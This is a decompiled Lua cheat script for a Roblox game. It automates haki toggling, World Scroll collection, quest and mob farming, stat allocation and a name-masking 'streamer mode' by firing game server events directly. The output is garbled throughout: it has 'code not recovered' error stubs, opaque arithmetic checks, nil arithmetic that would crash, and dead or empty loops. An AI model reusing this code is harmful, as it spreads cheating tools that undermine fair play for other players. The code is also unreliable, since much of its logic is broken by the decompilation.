	r800002_20 = r800002_19 // r1_12
	getgenv().BusoLog = getgenv().BusoLog ~= false
	getgenv().LastBusoPress = getgenv().LastBusoPress or 0
	getgenv().BusoPresses = getgenv().BusoPresses or 0
	r800001_23 = r800001_22 // 240
	getgenv().busoIsUp = (function(upv1)
		return function(r9)
			if not r9 then
				r9 = upv1.Character
				if not r9 then
					return nil
				end
			end
			if r9.Parent then
				return r9:FindFirstChild(upv1.Name .. "Buso") ~= nil
			end
			return nil
		end
	end)(r22)
	getgenv().pressBuso = function(...)
		do
			local r130
			local function fnR3027(...)
				r130:WaitForChild("Events"):WaitForChild("Haki"):FireServer("Buso")
			end
		end
		if os.clock() - (getgenv().LastBusoPress or 0) < (getgenv().BusoPressGap or 1) then
			return false
		end
		getgenv().LastBusoPress = os.clock()
		getgenv().BusoPresses = (getgenv().BusoPresses or 0) + 1
		pcall(function()
			r130:WaitForChild("Events"):WaitForChild("Haki"):FireServer("Buso")
		end)
		local r1_4 = getgenv().BusoLog ~= false
		return true
	end
	task.spawn((function(upv1)
		return function(...)
			while task.wait(0.3) do
				local character = upv1.Character
				if not (character and character.Parent) then continue end
				local humanoid = character:FindFirstChildOfClass("Humanoid")
				if not (humanoid and not (humanoid.Health <= 0)) then continue end
				local r2_1 = getgenv().busoIsUp(character)
				if r2_1 == nil then continue end
				if getgenv().Buso then
					if not r2_1 then
						getgenv().pressBuso("ON")
					end
				else
					if getgenv().BusoAutoOff ~= false and r2_1 then
						getgenv().pressBuso("OFF")
					end
				end
			end
		end
	end)(r22))
	r2_297 = getgenv()
	r4_186 = tonumber(getgenv().ScrollRange) or 18
end
r2_297.ScrollRange = r4_186
r2_298 = getgenv()
r4_187 = tonumber(getgenv().ScrollRate)
r1_13 = r1_12 + 2056929475
if not (r4_187) then
	r4_187 = 2
end
r2_298.ScrollRate = r4_187
getgenv().ScrollFireTries = tonumber(getgenv().ScrollFireTries) or 12
getgenv().ScrollTravelMax = tonumber(getgenv().ScrollTravelMax) or 45
r800001_24 = r800001_23 // 48
getgenv().ScrollHoldMax = tonumber(getgenv().ScrollHoldMax) or 90
getgenv().ScrollAckWait = tonumber(getgenv().ScrollAckWait) or 15
getgenv().ScrollMinLevel = tonumber(getgenv().ScrollMinLevel) or 325
getgenv().ScrollWantCount = tonumber(getgenv().ScrollWantCount) or 1
r2_305 = getgenv()
r4_194 = tonumber
r9_31 = getgenv
r10_36 = r800002_20 * r1_13
if r800001_24 + 520209187 == 364527692 then
	error("code not recovered")
end
r800002_21 = r10_36
r2_305.ScrollCampRange = r4_194(r9_31().ScrollCampRange) or 25
getgenv().ScrollCampRate = tonumber(getgenv().ScrollCampRate) or 0.5
r2_307 = getgenv()
r4_197 = tonumber
r9_32 = getgenv()
if r1_13 + 155984619 == 510242477 then
	error("code not recovered")
end
r2_307.ScrollStaleMax = r4_197(r9_32.ScrollStaleMax) or 10
r2_308 = getgenv()
r4_199 = getgenv().ScrollsTaken
r800001_25 = bit32.band(r800001_24, 1478152609)
if not (r4_199) then
	r4_199 = 0
end
r2_308.ScrollsTaken = r4_199
getgenv().ScrollFails = getgenv().ScrollFails or 0
getgenv().ScrollBlockReason = "waiting for a scroll"
local r2_310 = function(...)
	return game.PlaceId == 3978370137
end
local r3_163 = function(...)
	local r2 = getgenv().ScrollMinLevel
	if r2 then
		if r2 <= 0 then
			return true
		end
	else
		r2 = 325
	end
	return (Level() or 0) >= r2
end
local r4_201 = function(...)
	local character = r22.Character
	if character then
		local Humanoid = character:FindFirstChildOfClass("Humanoid")
		local child = character:FindFirstChild("HumanoidRootPart")
		if (Humanoid and (0 < Humanoid.Health)) and (child ~= nil) then
			return true
		end
	end
	return false
end
local r9_33 = function(...)
	local r10 = r22.Character
	if r10 then
		r10 = r10:FindFirstChild("HumanoidRootPart")
	end
	local WorldScrollCF = getgenv().WorldScrollCF
	if r10 then
		if WorldScrollCF then
			return (WorldScrollCF.Position - r10.Position).Magnitude <= (getgenv().ScrollCampRange or 25)
		end
		return false
	end
	return false
end
getgenv().ScrollHoldLive = function(...)
	if getgenv().ScrollHold ~= true then
		return false
	end
	if getgenv().GettingScroll ~= true then
		return false
	end
	return tick() - (getgenv().ScrollHeartbeat or 0) < (getgenv().ScrollStaleMax or 10)
end
local worldScrollCount = function(...)
	do
		local r130, r22
		local function fnR1226(...)
			return r130:JSONDecode(r22)
		end
	end
	local r8 = r130:FindFirstChild("Stats" .. r22.Name)
	if r8 then
		local Inventory = r8:FindFirstChild("Inventory")
		if Inventory then
			local Inventory2 = Inventory:FindFirstChild("Inventory")
			if Inventory2 then
				local Value = Inventory2.Value
				if not Value then
					return 0
				end
				if Value ~= "" then
					local r4_2, r5 = pcall(function()
						return r136:JSONDecode(Value)
					end)
					if r4_2 then
						if type(r5) ~= "table" then
							return 0
						end
						local r4_3 = tonumber(r5["World Scroll"])
						if r4_3 then
							return r4_3
						end
						return 0
					end
					return 0
				end
				return 0
			end
		end
	end
	return 0
end
local r11_29 = function(...)
	local child = workspace:FindFirstChild("Effects")
	if child then
		local child_2 = child:FindFirstChild("World Scroll")
		if child_2 then
			return child_2
		end
	end
	return workspace:FindFirstChild("World Scroll")
end
local r12_14 = function(...)
	if not r4 then
		return nil
	end
	if r4:IsA("ProximityPrompt") then
		return r4
	end
	local proximityPrompt = nil
	pcall(function()
		proximityPrompt = r4:FindFirstChildWhichIsA("ProximityPrompt", true)
	end)
	return proximityPrompt
end
local r59_5 = function(...)
	if not r23 then
		return nil
	end
	if r23:IsA("BasePart") then
		return r23
	end
	if r23:IsA("Model") and r23.PrimaryPart then
		return r23.PrimaryPart
	end
	local basePart = nil
	pcall(function()
		basePart = r23:FindFirstChildWhichIsA("BasePart", true)
	end)
	return basePart
end
local r60_1 = (function(upv1, upv2, upv3)
	return function(...)
		local r11 = upv1(upv2())
		local r8 = upv3.Character
		if r8 then
			r8 = r8:FindFirstChild("HumanoidRootPart")
			if r11 then
				if r8 then
					return (r11.Position - r8.Position).Magnitude
				end
				return math.huge
			end
		elseif r11 then
			if r8 then
				return (r11.Position - r8.Position).Magnitude
			end
			return math.huge
		end
		return math.huge
	end
end)(r59, r11, r22)
local r61_2 = function(...)
	local r1 = getgenv().ScrollRange
	if r1 then
		if r16 then
			pcall(function()
				local MaxActivationDistance = r16.MaxActivationDistance
				if MaxActivationDistance and (MaxActivationDistance > 0) then
					r1 = math.min(r1, MaxActivationDistance)
					return
				end
			end)
			return r1
		end
	else
		r1 = 18
		if r16 then
			pcall(function()
				local MaxActivationDistance_2 = r16.MaxActivationDistance
				if MaxActivationDistance_2 and (MaxActivationDistance_2 > 0) then
					r1 = math.min(r1, MaxActivationDistance_2)
					return
				end
			end)
			return r1
		end
	end
	return r1
end
local r146_2 = function(...)
	local r2 = r11()
	if r2 then
		return r60() <= r61(r12(r2))
	end
	return false
end
local r148_2 = function(...)
	return (pcall(r147))
end
r800002_22 = bit32.lshift(r800002_21, 12)
local scrollGrabReady = function(...)
	do
		local r12, r59
		local function fnR4220(...)
			local Enabled = r12.Enabled
			if r59 + 98716487 ~= 267971521 then
				r59 = bit32.bxor(r59, 1692026179)
				if Enabled ~= false then
					return
				end
			elseif Enabled ~= false then
				return
			end
		end
	end
	local Effects = workspace:FindFirstChild("Effects")
	if Effects then
		local World_Scroll = Effects:FindFirstChild("World Scroll")
		if World_Scroll then
			if World_Scroll.Parent then
				local ProximityPrompt = World_Scroll:FindFirstChild("ProximityPrompt")
				local magnitude, r3_5
				if not ProximityPrompt then
					local r11_1 = r12(World_Scroll)
					if not r11_1 then
						return false, "the scroll has no prompt", false
					end
					local r13_1 = true
					pcall(function()
						if r11_1.Enabled ~= false then
							return
						end
						r13_1 = false
					end)
					if not r13_1 then
						return false, "the prompt is not active yet", false
					end
					local r4_2 = r59(World_Scroll)
					local r3_3 = r22.Character
					if r3_3 then
						r3_3 = r3_3:FindFirstChild("HumanoidRootPart")
						if not r4_2 then
							return false, "cannot tell how far the scroll is", false
						end
					elseif not r4_2 then
						return false, "cannot tell how far the scroll is", false
					end
					if r3_3 then
						magnitude = (r4_2.Position - r3_3.Position).Magnitude
						if r61(r11_1) < magnitude then
							r3_5 = false
							return false, string.format("too far to grab it (%d studs)", math.floor(magnitude)), r3_5
						end
						return true, nil, false
					end
					return false, "cannot tell how far the scroll is", false
				end
				local r13 = true
				pcall(function()
					if ProximityPrompt.Enabled ~= false then
						return
					end
					r13 = false
				end)
				if not r13 then
					return false, "the prompt is not active yet", false
				end
				local r4_1 = r59(World_Scroll)
				local r3_2 = r22.Character
				local function formatStatus()
					if r3_2 then
						magnitude = (r4_1.Position - r3_2.Position).Magnitude
						if r61(ProximityPrompt) < magnitude then
							r3_5 = false
							return false, string.format("too far to grab it (%d studs)", math.floor(magnitude)), r3_5
						end
						return true, nil, false
					end
					return false, "cannot tell how far the scroll is", false
				end
				if r3_2 then
					r3_2 = r3_2:FindFirstChild("HumanoidRootPart")
					if r4_1 then
						return formatStatus()
					end
				elseif r4_1 then
					return formatStatus()
				end
				return false, "cannot tell how far the scroll is", false
			end
			return false, "no scroll in the world", true
		end
	end
	return false, "no scroll in the world", true
end
getgenv().ScrollGrabReady = scrollGrabReady
local collectWorldScroll = function(...)
	local r5, r7 = r154()
	if r5 then
		local r11 = r10()
		getgenv().ScrollBlockReason = "firing the prompt"
		for r1_1 = 1, getgenv().ScrollFireTries or 12 do
			if getgenv().AutoWorldScroll then
				if r4() then
					local r1_3, r7_1, r3_1 = r154()
					if r1_3 then
						r148()
						task.wait(0.25)
						if r11 < r10() then
							getgenv().ScrollsTaken = (getgenv().ScrollsTaken or 0) + 1
							getgenv().ScrollBlockReason = "got the scroll"
							return true
						end
						continue
					end
					task.wait(0.5)
					if r11 < r10() then
						getgenv().ScrollsTaken = (getgenv().ScrollsTaken or 0) + 1
						getgenv().ScrollBlockReason = "got the scroll"
						return true
					end
					local genv = getgenv()
					if r3_1 then
						r7_1 = "someone else took it"
					end
					genv.ScrollBlockReason = r7_1
					return false
				end
				getgenv().ScrollBlockReason = "died before grabbing it"
				return false
			end
			break
		end
		getgenv().ScrollFails = (getgenv().ScrollFails or 0) + 1
		getgenv().ScrollBlockReason = "the prompt gave nothing"
		return false
	end
	getgenv().ScrollBlockReason = r7
	return false
end
getgenv().WorldScrollCount = worldScrollCount
r1_14 = r1_13 + 117069678
getgenv().CollectWorldScroll = collectWorldScroll
getgenv().ScrollIsOut = function(...)
	return r11() ~= nil
end
local scrollNeeded = function(...)
	return r159() < (tonumber(getgenv().ScrollWantCount) or 1)
end
getgenv().ScrollNeeded = scrollNeeded
task.spawn((function(upv2, upv3, scrollNeeded, upv5, upv6, upv7, upv8, upv9, upv10, upv11, upv12, upv13)
	return function(...)
		local state = 1
		local r1, scrollRate, r1_2, r1_3, r1_6, r5_3, r3_6, r5_1, r3_1, r7_1, r7_5
		while true do
			if state == 1 then
				while true do
					r1 = task.wait
					scrollRate = getgenv().ScrollRate
					if not (scrollRate) then
						state = 341
						break
					end
					if not (r1(scrollRate)) then
						state = 343
						break
					end
					if not (getgenv().GettingScroll or not getgenv().AutoWorldScroll or not upv2()) then
						if not (upv3()) then
							state = 117
							break
						end
						if scrollNeeded() then
							state = 8
							break
						else
							getgenv().ScrollBlockReason = "you already have a scroll"
						end
					end
				end
			elseif state == 341 then
				r3_1 = 2
				state = 342
			elseif state == 342 then
				if r1(r3_1) then
					local function chooseNextState9()
						r1 = task.wait
						r3_1 = getgenv().ScrollRate
						if r3_1 then
							state = 342
						else
							state = 341
						end
					end
					if getgenv().GettingScroll or not getgenv().AutoWorldScroll or not upv2() then
						chooseNextState9()
					else
						if upv3() then
							if scrollNeeded() then
								if upv5() then
									getgenv().ScrollHeartbeat = tick()
									getgenv().GettingScroll = true
									getgenv().ScrollHold = true
									getgenv().ScrollCampStart = tick()
									getgenv().ScrollBlockReason = "pausing the other farms"
									r1_2 = tick()
									while true do
										getgenv().ScrollHeartbeat = tick()
										task.wait(0.1)
										local autofarm = getgenv().autofarm
										r5_1 = not autofarm
										if autofarm then
											r5_1 = getgenv().ScrollAckFarm
										end
										local function computeResult11()
											r3_6 = tick() - r1_2
											r7_1 = getgenv().ScrollAckWait
											if r7_1 then
											else
												r7_1 = 15
											end
											if r3_6 > r7_1 or not upv6() then
												if upv7.Enabled then
													upv8()
												else
												end
												if getgenv().EndFishingSession then
													pcall(getgenv().EndFishingSession)
												end
												task.wait(0.2)
												return 1
											else
												return 2
											end
										end
										if r5_1 then
											local autoFishing = getgenv().AutoFishing
											r5_1 = not autoFishing
											local function computeResult12()
												if upv7.Enabled then
													upv8()
												else
												end
												if getgenv().EndFishingSession then
													pcall(getgenv().EndFishingSession)
												end
												task.wait(0.2)
												return 1
											end
											if autoFishing then
												if getgenv().ScrollAckFish then
													local exitBranch = computeResult12()
													if exitBranch == 1 then
														break
													end
												else
													local exitBranch = computeResult11()
													if exitBranch == 1 then
														break
													elseif exitBranch == 2 then
														continue
													end
												end
											else
												if r5_1 then
													local exitBranch = computeResult12()
													if exitBranch == 1 then
														break
													end
												else
													local exitBranch = computeResult11()
													if exitBranch == 1 then
														break
													elseif exitBranch == 2 then
														continue
													end
												end
											end
										else
											local exitBranch = computeResult11()
											if exitBranch == 1 then
												break
											elseif exitBranch == 2 then
												continue
											end
										end
									end
									state = 334
								else
									chooseNextState9()
								end
							else
								getgenv().ScrollBlockReason = "you already have a scroll"
								r1 = task.wait
								r3_1 = getgenv().ScrollRate
								if r3_1 then
									state = 342
								else
									state = 341
								end
							end
						else
							getgenv().ScrollBlockReason = "level is too low"
							r1 = task.wait
							r3_1 = getgenv().ScrollRate
							if r3_1 then
								state = 342
							else
								state = 341
							end
						end
					end
				else
					state = 343
				end
			elseif state == 334 then
				while true do
					if not (upv6()) then
						if upv7.Enabled then
							upv8()
						end
						if scrollNeeded() then
							state = 339
							break
						end
						getgenv().ScrollBlockReason = "got the scroll - back to farming"
						state = 339
						break
					end
					getgenv().ScrollHeartbeat = tick()
					if upv5() then
						r1_3 = upv9()
						if r1_3 then
							if upv10() then
								if upv7.Enabled then
									upv8()
									state = 379
									break
								end
								state = 379
								break
							end
							state = 363
							break
						end
						state = 363
						break
					end
					getgenv().ScrollBlockReason = "waiting to respawn"
					if upv7.Enabled then
						upv8()
					end
					task.wait(1)
				end
			elseif state == 339 then
				getgenv().GettingScroll = false
				getgenv().ScrollHold = false
				getgenv().ScrollHeartbeat = 0
				getgenv().AlreadyTweenFishing = false
				r1 = task.wait
				r3_1 = getgenv().ScrollRate
				if r3_1 then
					state = 342
				else
					state = 341
				end
			elseif state == 379 then
				pcall(upv11)
				task.wait(getgenv().ScrollCampRate or 0.5)
				state = 334
			elseif state == 363 then
				if r1_3 then
					getgenv().ScrollBlockReason = "a scroll is out - moving onto it"
					upv12(r1_3)
					task.wait(getgenv().ScrollCampRate or 0.5)
					state = 334
				else
					if upv13() then
						getgenv().ScrollBlockReason = "camping the spot - no scroll yet"
						task.wait(getgenv().ScrollCampRate or 0.5)
						state = 334
					else
						getgenv().ScrollBlockReason = "heading to the scroll spot"
						if not (upv7.Enabled) then
							pcall(TweenToWorldScroll)
						end
						r1_6 = tick()
						while true do
							getgenv().ScrollHeartbeat = tick()
							task.wait(0.25)
							if upv13() or upv9() or not upv7.Enabled or not upv5() then
								state = 372
								break
							end
							r5_3 = tick() - r1_6
							r7_5 = getgenv().ScrollTravelMax
							if r7_5 then
							else
								r7_5 = 45
							end
							if r5_3 > r7_5 or not upv6() then
								state = 372
								break
							else
							end
						end
					end
				end
			elseif state == 372 then
				if upv13() and upv7.Enabled then
					upv8()
				end
				task.wait(0.2)
				state = 334
			elseif state == 343 then
				return
			end
		end
	end
end)(r2, r3, scrollNeeded, r4, r161, r69, r70, r11, r146, r155, r169, r9))
task.spawn((function(upv1, upv3, upv4, upv5, upv6, upv7, upv8, upv9, upv10, upv11)
	return function(...)
		local state = 1
		local localPlayer, replicatedStorage, r27, r2, humanoidRootPart2, compassGuider, r5_6, r5_10, r8_2, r7_6, r5_8, r8_3, r17, r8_5, nPCs, islands, fishmanIsland, building, r12, r10_1, r13_4, r14_2, r11, nPCs2, r2_2, r12_1, r13_1, r2_1, r7_16, r9_3, r7_11, skills, r8_8, r7_3
		while true do
			local function chooseNextState10()
				if upv4.Enabled then
					upv5()
					upv4.Enabled = false
					state = 2
					return 1
				end
				state = 2
				return 1
			end
			if state == 1 then
				localPlayer = game:GetService("Players").LocalPlayer
				local r9 = 3139573 + nil
				replicatedStorage = game:GetService("ReplicatedStorage")
				game:GetService("TeleportService")
				r27 = function()
					local character = localPlayer.Character
					if character then
						local humanoid = character:FindFirstChild("Humanoid")
						local humanoidRootPart = character:FindFirstChild("HumanoidRootPart")
						if humanoid and 0 < humanoid.Health and humanoidRootPart and upv3 ~= nil then
							return true
						end
						return false
					end
					if upv1 then
						return false
					end
				end
				r2 = r9
				state = 2
			elseif state == 2 then
				while true do
					if not (task.wait()) then
						return
					end
					if r27(nil + 2413316255) then
						humanoidRootPart2 = localPlayer.Character.HumanoidRootPart
						compassGuider = replicatedStorage:FindFirstChild("CompassGuider")
						if compassGuider then
							compassGuider:FindFirstChild("Traveling Merchant")
						end
						if getgenv().autofarm then
							if getgenv().ScrollHoldLive ~= nil and getgenv().ScrollHoldLive() then
								if upv4.Enabled then
									upv5()
									upv4.Enabled = false
								end
								getgenv().ScrollAckFarm = true
								while true do
									if not (getgenv().ScrollHoldLive()) then
										getgenv().ScrollAckFarm = false
										task.wait(0.2)
										state = 2
										break
									else
										task.wait(0.1)
									end
								end
								break
							end
							if getgenv().AutoFishing then
								state = 121
								break
							end
							r5_6 = replicatedStorage:FindFirstChild("CompassGuider")
							if r5_6 then
								r5_6 = replicatedStorage.CompassGuider:FindFirstChild("Traveling Merchant")
							end
							if getgenv().AutoMerchant and r5_6 and not getgenv().AlreadyGoToMerchant then
								if upv4.Enabled then
									upv5()
									upv4.Enabled = false
									state = 18
									break
								end
								state = 18
								break
							end
							state = 24
							break
						end
						while true do
							task.wait()
							if getgenv().autofarm then
								state = 2
								break
							end
						end
						break
					else
						if upv4.Enabled then
							upv5()
							upv4.Enabled = false
						end
					end
				end
			elseif state == 121 then
				while true do
					task.wait()
					local autoFishing = getgenv().AutoFishing
					r7_3 = not autoFishing
					if autoFishing then
						r7_3 = not r27(189841475)
					end
					if r7_3 then
						break
					else
						r7_3 = getgenv().ScrollHoldLive ~= nil
						if r7_3 and getgenv().ScrollHoldLive() then
							break
						else
							continue
						end
					end
				end
				state = 2
			elseif state == 18 then
				while true do
					task.wait(1)
					r5_10 = replicatedStorage:FindFirstChild("CompassGuider")
					if r5_10 then
						r5_10 = replicatedStorage.CompassGuider:FindFirstChild("Traveling Merchant")
					end
					local autoMerchant = getgenv().AutoMerchant
					r8_2 = not autoMerchant
					if autoMerchant then
						if not r5_10 or getgenv().AlreadyGoToMerchant or not r27(189841475) then
							state = 23
							break
						end
					else
						if r8_2 or getgenv().AlreadyGoToMerchant or not r27(189841475) then
							state = 23
							break
						end
					end
				end
			elseif state == 23 then
				if r27(189841475) and getgenv().autofarm then
					state = 24
				else
					state = 2
				end
			elseif state == 24 then
				if getgenv().Glide and game.PlaceId == 3978370137 then
					while true do
						task.wait()
						local glide = getgenv().Glide
						r7_6 = not glide
						if glide then
							if not r27(189841475) then
								state = 28
								break
							end
						else
							if r7_6 then
								state = 28
								break
							end
						end
					end
				else
					state = 28
				end
			elseif state == 28 then
				r5_8 = replicatedStorage:FindFirstChild("Stats" .. localPlayer.Name)
				if r5_8 then
					r5_8 = r5_8:FindFirstChild("Skills")
					if r5_8 then
						r5_8 = r5_8:FindFirstChild("skyWalk")
						if r5_8 then
							r5_8 = r5_8.Value == true
						end
					end
				end
				local function runLevel()
					if r27(189841475) then
						r17 = Level()
						if r17 then
							local r7_10 = upv8()
							r8_5 = upv9()
							if getgenv().haki and game.PlaceId == 3978370137 and not r7_10 then
								if r8_5 then
									state = 102
								else
									if r17 >= 80 and upv6() >= 25000 then
										state = 102
									else
										state = 41
									end
								end
							else
								state = 41
							end
						else
							state = 2
						end
					else
						state = 2
					end
				end
				if getgenv().GetGeppo and game.PlaceId == 3978370137 then
					r8_3 = Level() or 0
					if r8_3 >= 125 and upv6() >= 50000 and not r5_8 then
						while true do
							task.wait(0.1)
							r7_11 = replicatedStorage:FindFirstChild("Stats" .. localPlayer.Name)
							if r7_11 then
								skills = r7_11:FindFirstChild("Skills")
								if skills then
									local skyWalk = skills:FindFirstChild("skyWalk")
									if skyWalk and skyWalk.Value == true then
										r5_8 = true
									end
								end
							end
							local getGeppo = getgenv().GetGeppo
							r8_8 = not getGeppo
							if getGeppo then
								if not r27(189841475) or r5_8 then
									state = 119
									break
								end
							else
								if r8_8 or r5_8 then
									state = 119
									break
								end
							end
						end
					else
						runLevel()
					end
				else
					runLevel()
				end
			elseif state == 119 then
				if r27(189841475) and getgenv().autofarm then
					upv5()
					upv7()
					task.wait(0.5)
				end
				state = 2
			elseif state == 102 then
				r2_1 = r2 + nil
				if upv4.Enabled then
					upv5()
					upv4.Enabled = false
				end
				while true do
					task.wait(0.1)
					r7_16 = upv8()
					local haki = getgenv().haki
					r9_3 = not haki
					if haki then
						if not r27(189841475) or r7_16 then
							state = 107
							break
						end
					else
						if r9_3 or r7_16 then
							state = 107
							break
						end
					end
				end
			elseif state == 107 then
				if r27(189841475) and getgenv().autofarm then
					upv5()
					upv7()
					task.wait(0.5)
				end
				r2 = r2_1 + 2391353876
				state = 2
			elseif state == 41 then
				upv10()
				if game.PlaceId ~= 3978370137 then
					if game.PlaceId ~= 7465136166 then
						state = 2
					else
						nPCs2 = workspace:FindFirstChild("NPCs")
						if nPCs2 then
							if upv11:WaitForChild("Quest"):WaitForChild("Main").Visible ~= false then
								state = 91
							else
								if upv4.Enabled then
									upv5()
									upv4.Enabled = false
								end
								TweenToSP()
								while true do
									task.wait(0.1)
									if not (upv4.Enabled == false or not getgenv().autofarm or not r27(189841475)) then continue end
									r2_2 = r2 + nil
									if getgenv().autofarm and r27(189841475) then
										local events = replicatedStorage:WaitForChild("Events")
										events:WaitForChild("Quest"):InvokeServer(unpack({ { "npcChat", true } }))
										task.wait(0.5)
										local events = game:GetService("ReplicatedStorage"):WaitForChild("Events")
										events:WaitForChild("Quest"):InvokeServer(unpack({ { "takequest", "Help PJ" } }))
										task.wait(0.5)
										r2 = r2_2 + 2223474780
										state = 91
										break
									end
									r2 = r2_2 + 2223474780
									state = 2
									break
								end
							end
						else
							state = 2
						end
					end
				else
					nPCs = workspace:FindFirstChild("NPCs")
					if nPCs then
						islands = workspace:FindFirstChild("Islands")
						if islands then
							fishmanIsland = islands:FindFirstChild("Fishman Island")
							if fishmanIsland then
								building = fishmanIsland:FindFirstChild("Building")
								r12 = false
								if building and (humanoidRootPart2.Position - building:GetPivot().Position).Magnitude > 2000 then
									r12 = true
								end
								r10_1 = not building
								if building then
									if r12 then
										r10_1 = r12
										state = 65
									else
										r10_1 = r12
										state = 50
									end
								else
									if r10_1 then
										r10_1 = r10_1
										state = 65
									else
										r10_1 = r10_1
										state = 50
									end
								end
							else
								state = 2
							end
						else
							state = 2
						end
					else
						state = 2
					end
				end
			elseif state == 91 then
				if nPCs2:FindFirstChild("Crazy Wolf") then
					r12_1 = TweenToMob
					r13_1 = { MobName = "Crazy Wolf" }
					r13_1.Speed = getgenv().TweenSpeedMaster or 70
					r13_1.Offset = Vector3.new(0, 9, 0)
					r13_1.Container = nPCs2
					r12_1(r13_1)
					state = 2
				else
					if upv4.Enabled == true then
						upv5()
						upv4.Enabled = false
					end
					task.wait(0.5)
					TweenToSP()
					while true do
						task.wait(0.5)
						if nPCs2:FindFirstChild("Crazy Wolf") or not getgenv().autofarm or not r27(189841475) then
							local exitBranch = chooseNextState10()
							if exitBranch == 1 then
								break
							end
						end
					end
				end
			elseif state == 65 then
				if getgenv().autofarm then
					TweenToFishManIsland()
					while true do
						task.wait()
						if upv4.Enabled == false or not getgenv().autofarm or not r27(189841475) then
							if getgenv().autofarm and r27(189841475) then
								state = 69
								break
							end
							state = 2
							break
						end
					end
				else
					state = 2
				end
			elseif state == 69 then
				while true do
					task.wait(0.2)
					local autofarm = getgenv().autofarm
					r11 = not autofarm
					if autofarm then
						if not r27(189841475) then
							upv5()
							upv4.Enabled = false
							break
						else
							if fishmanIsland:FindFirstChild("Building") then
								break
							else
								continue
							end
						end
					else
						if r11 then
							upv5()
							upv4.Enabled = false
							break
						else
							if fishmanIsland:FindFirstChild("Building") then
								break
							else
								continue
							end
						end
					end
				end
				state = 74
			elseif state == 74 then
				if getgenv().autofarm and r27(189841475) then
					TweenFishmanSetSpawn()
					while true do
						task.wait(0.5)
						if not (upv4.Enabled == false or not getgenv().autofarm or not r27(189841475)) then continue end
						task.wait(3)
						if getgenv().autofarm and r27(189841475) then
							local r10_4 = { { "npcChat", true } }
							local events = replicatedStorage:WaitForChild("Events")
							events:WaitForChild("Quest"):InvokeServer(unpack(r10_4))
							task.wait(1.5)
							replicatedStorage:WaitForChild("Events"):WaitForChild("SetSpawn"):FireServer()
							task.wait(1)
							state = 2
							break
						end
						state = 2
						break
					end
				else
					state = 2
				end
			elseif state == 50 then
				local visible = upv11:WaitForChild("Quest"):WaitForChild("Main").Visible
				if r17 >= 190 and visible == false then
					upv4.Enabled = false
					TweenToBecky()
					while true do
						task.wait(0.1)
						if not (upv4.Enabled == false or not getgenv().autofarm or not r27(189841475)) then continue end
						if getgenv().autofarm and r27(189841475) then
							local events = replicatedStorage:WaitForChild("Events")
							events:WaitForChild("Quest"):InvokeServer(unpack({ { "npcChat", true } }))
							task.wait(0.5)
							local events = replicatedStorage:WaitForChild("Events")
							events:WaitForChild("Quest"):InvokeServer(unpack({ { "takequest", "Help becky" } }))
							task.wait(0.5)
							state = 55
							break
						end
						state = 2
						break
					end
				else
					state = 55
				end
			elseif state == 55 then
				if nPCs:FindFirstChild("Fishman Karate User") then
					r13_4 = TweenToMob
					r14_2 = { MobName = "Fishman Karate User" }
					r14_2.Speed = getgenv().TweenSpeedMaster or 70
					r14_2.Offset = Vector3.new(0, 9, 0)
					r14_2.Container = nPCs
					r13_4(r14_2)
					state = 2
				else
					if upv4.Enabled == true then
						upv5()
						upv4.Enabled = false
						r2 = r2 + nil + 2391353876
					end
					task.wait(0.5)
					TweenToSP()
					while true do
						task.wait(0.5)
						if nPCs:FindFirstChild("Fishman Karate User") or not getgenv().autofarm or not r27(189841475) then
							local exitBranch = chooseNextState10()
							if exitBranch == 1 then
								break
							end
						end
					end
				end
			end
		end
	end
end)("DevConsoleWindow", r133, r69, r70, r152, r48, r57, r58, r16, r135))
task.spawn((function(upv1)
	return function(...)
		while task.wait(0.1) do
			if getgenv().AddStrength then
				upv1()
				wait(0.1)
			end
		end
	end
end)(r127))
task.spawn((function(upv1)
	return function(...)
		while task.wait(0.1) do
			if getgenv().AddDefense then
				upv1()
				wait(0.1)
			end
		end
	end
end)(r129))
r800001_26 = r800001_25 - r1_14
task.spawn((function(upv1)
	return function(...)
		while task.wait(0.1) do
			if getgenv().AddStamina then
				upv1()
				wait(0.1)
			end
		end
	end
end)(r128))
task.spawn((function(upv1)
	return function(...)
		while task.wait(0.1) do
			if getgenv().AddGun then
				upv1()
				wait(0.1)
			end
		end
	end
end)(r138))
local r3_169 = function(...)
	while task.wait(0.1) do
		if getgenv().AddSword then
			r139()
			wait(0.1)
		end
	end
end
task.spawn(r3_169)
task.spawn((function(upv2, upv3, upv4, upv5)
	return function(...)
		local coreGui = game:GetService("CoreGui")
		local r2 = setmetatable({}, { __mode = "k" })
		local r3_1 = setmetatable({}, { __mode = "k" })
		local r9 = nil
		local r11 = false
		getgenv().StreamerMode = getgenv().StreamerMode == true
		getgenv().StreamerHideMe = getgenv().StreamerHideMe ~= false
		getgenv().StreamerHideAll = getgenv().StreamerHideAll == true
		local r4 = getgenv()
		local streamerMaskMe = getgenv().StreamerMaskMe
		if streamerMaskMe then
			r4.StreamerMaskMe = streamerMaskMe
		else
			r4.StreamerMaskMe = "You"
		end
		getgenv().StreamerMaskOther = getgenv().StreamerMaskOther or "Player"
		getgenv().StreamerRate = getgenv().StreamerRate or 0.4
		getgenv().StreamerHidden = 0
		getgenv().StreamerCoreGuis = getgenv().StreamerCoreGuis or { "PlayerList", "ExperienceChat", "Chat", "BubbleChat" }
		getgenv().StreamerMinName = getgenv().StreamerMinName or 3
		local r4_5 = function(arg1)
			if arg1 ~= upv2 then
				if getgenv().StreamerHideAll ~= true then
					return nil
				end
				local streamerMaskOther = getgenv().StreamerMaskOther
				if streamerMaskOther then
					return streamerMaskOther
				end
				return "Player"
			end
			if getgenv().StreamerHideMe ~= false then
				local streamerMaskMe = getgenv().StreamerMaskMe
				if streamerMaskMe then
					return streamerMaskMe
				end
				return "You"
			end
			return nil
		end
		getgenv().StreamerNamesFor = function(s31)
			if not s31 then
				return nil
			end
			if getgenv().StreamerMode ~= true then
				return s31.DisplayName, s31.Name
			end
			local s1 = r4_5(s31)
			if not (upv3 > 4235) then
				if s1 then
					return s1, s1
				end
				return s31.DisplayName, s31.Name
			end
			while true do
			end
		end
		local r5_2 = function()
			local s11 = {}
			local s13 = {}
			local s15 = tonumber(getgenv().StreamerMinName) or 3
			local s6 = function(t32, t33, t34)
				if type(t33) ~= "string" then
					return
				end
				if #t33 < s15 then
					return
				end
				local t1 = string.lower(t33)
				if s13[t1] then
					return
				end
				s13[t1] = true
				s11[#s11 + 1] = { name = t33, low = t1, mask = t34 }
			end
			for _, s4_1 in ipairs(upv4:GetPlayers()) do
				while true do
					local s9 = r4_5(s4_1)
					if s9 then
						s6(515019618, s4_1.Name, s9)
						s6(515019618, s4_1.DisplayName, s9)
